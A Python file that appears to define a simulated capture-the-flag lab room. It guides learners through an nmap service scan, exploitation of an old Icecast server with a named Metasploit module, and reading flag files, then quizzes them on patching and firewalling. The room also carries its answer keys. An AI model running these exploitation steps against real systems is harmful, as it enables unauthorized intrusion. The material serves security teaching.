from ..sim.windows import WinHost
from .base import Q, Room, Task
from .common import add_attackbox


def build(m):
    add_attackbox(m)
    s = m.s
    win = WinHost("ICE-DJ", m.ip, {"Administrator": (500, "", True), "Guest": (501, "", False), "dj": (1002, "spinnin", True)}, {
        "C:\\inetpub\\icecast\\icecast.xml": "<icecast>\n  <admin-password>changeme</admin-password>\n  <port>8000</port>\n</icecast>\n",
        "C:\\Users\\dj\\Desktop\\user.txt": s.flag("on_air") + "\n",
        "C:\\Users\\dj\\Documents\\playlist.txt": "1. Monsoon Groove\n2. Harbour Lights\n3. Night Shift\n",
        "C:\\Users\\dj\\Documents\\station-notes.txt": "Remember to finally update Icecast, this 2.0.1 build is ancient.\n",
        "C:\\Users\\Administrator\\Desktop\\root.txt": s.flag("station_master") + "\n",
        "C:\\Windows\\System32\\drivers\\etc\\hosts": "127.0.0.1 localhost\n", "C:\\Windows\\win.ini": "; windows\n"})
    ports = [(3389, "ms-wbt-server", "Microsoft Terminal Services"),
             (8000, "http", "Icecast streaming media server 2.0.1")]
    m.targets[m.ip] = {"name": "ICE-DJ", "ping": True, "ttl": 127, "win": win, "vulns": {"icecast"}, "os": "Microsoft Windows 7 / Server 2008",
                       "ports": [{"port": p, "service": n, "version": v} for p, n, v in ports],
                       "info": "Service Info: Host: ICE-DJ; OS: Windows", "safe_scripts": "", "vuln_scripts": []}
    m.home_url = ""


ROOM = Room(
    id="ice-station", title="Ice Station", day="Day 8", level="Easy", minutes=60,
    summary="A radio station runs an ancient Icecast server on an odd port. Find it, exploit it with Metasploit, and take the whole machine.",
    learn=["Finding an unusual service", "Picking the right exploit", "Looting a Windows box", "Keeping software updated"], build=build,
    tasks=[
        Task("Find the odd service", """
<p>The station's computer is at <code>{IP}</code>. Scan it, and this time ask Nmap for service versions with <code>-sV</code>, because the interesting thing here is not a common port:</p>
<pre class=cmd>nmap -sV {IP}</pre>
<p>Most ports are the usual Windows ones. One is not: a media server listening on a high port. Note its name and version. Old software with a version number is a gift, because you can look up exactly which exploit fits.</p>""", [
            Q("port", "Which port runs the streaming media server?", answer=["8000", "8000/tcp"], shape="****", hint="Read the SERVICE column for the odd one out."),
            Q("service", "What software is running there?", answer=["icecast", "icecast 2.0.1", "icecast streaming media server"], shape="*******", hint="It streams audio."),
        ]),
        Task("Exploit it", """
<p>Open Metasploit and search for that software by name:</p>
<pre class=cmd>msfconsole</pre>
<pre class=cmd>search icecast</pre>
<p>There is one exploit. Select it, set the target and your listening address, and run it. Icecast here listens on port 8000, and the module already knows that.</p>
<pre class=cmd>use exploit/windows/http/icecast_header</pre>
<pre class=cmd>set RHOSTS {IP}</pre>
<pre class=cmd>set LHOST {ATTACK}</pre>
<pre class=cmd>run</pre>
<p>If nothing connects back, your LHOST is wrong: it must be your tun0 address, <code>{ATTACK}</code>.</p>""", [
            Q("module", "What is the full path of the exploit you used?", answer=["exploit/windows/http/icecast_header", "windows/http/icecast_header"], shape="exploit/windows/http/***", points=15),
            Q("eternalblue", "Would the EternalBlue (MS17-010) exploit have worked on this box?", kind="choice", answer="No, this box is not vulnerable to it; you must match the exploit to the service",
              options=["Yes, every Windows box is vulnerable to it", "No, this box is not vulnerable to it; you must match the exploit to the service"], hint="Try it if you like. The scan showed no SMB vulnerability here."),
        ]),
        Task("Take the loot", """
<p>You have a shell. Look around the Windows machine with <code>dir</code> and read files with <code>type</code>. Two flags are waiting: one on the DJ's desktop, one on the administrator's.</p>
<pre class=cmd>whoami</pre>
<pre class=cmd>cd C:\\Users\\dj\\Desktop</pre>
<pre class=cmd>dir</pre>
<pre class=cmd>type user.txt</pre>""", [
            Q("userflag", "What is the flag on the DJ's desktop?", answer=lambda s: s.flag("on_air"), shape="FLAG{...}", points=15, hint="C:\\Users\\dj\\Desktop\\user.txt"),
            Q("rootflag", "What is the flag on the administrator's desktop?", answer=lambda s: s.flag("station_master"), shape="FLAG{...}", points=20, hint="C:\\Users\\Administrator\\Desktop\\root.txt"),
        ]),
        Task("How should the station have stopped this?", """
<p>You are in. Now the lesson. The DJ even left a note admitting the software was ancient.</p>""", [
            Q("fix", "What is the single most important fix?", kind="choice", answer="Update Icecast to a current, patched version",
              options=["Change the DJ's password", "Update Icecast to a current, patched version", "Rename the computer", "Turn off the monitor at night"], hint="The exploit worked because of a known bug in old Icecast."),
            Q("expose", "The media server did not need to face the whole internet. What also helps?", kind="choice", answer="Only expose services that must be public, and firewall the rest",
              options=["Only expose services that must be public, and firewall the rest", "Use a louder alert sound", "Stream at a lower bitrate"], hint="Think about attack surface."),
        ]),
    ])
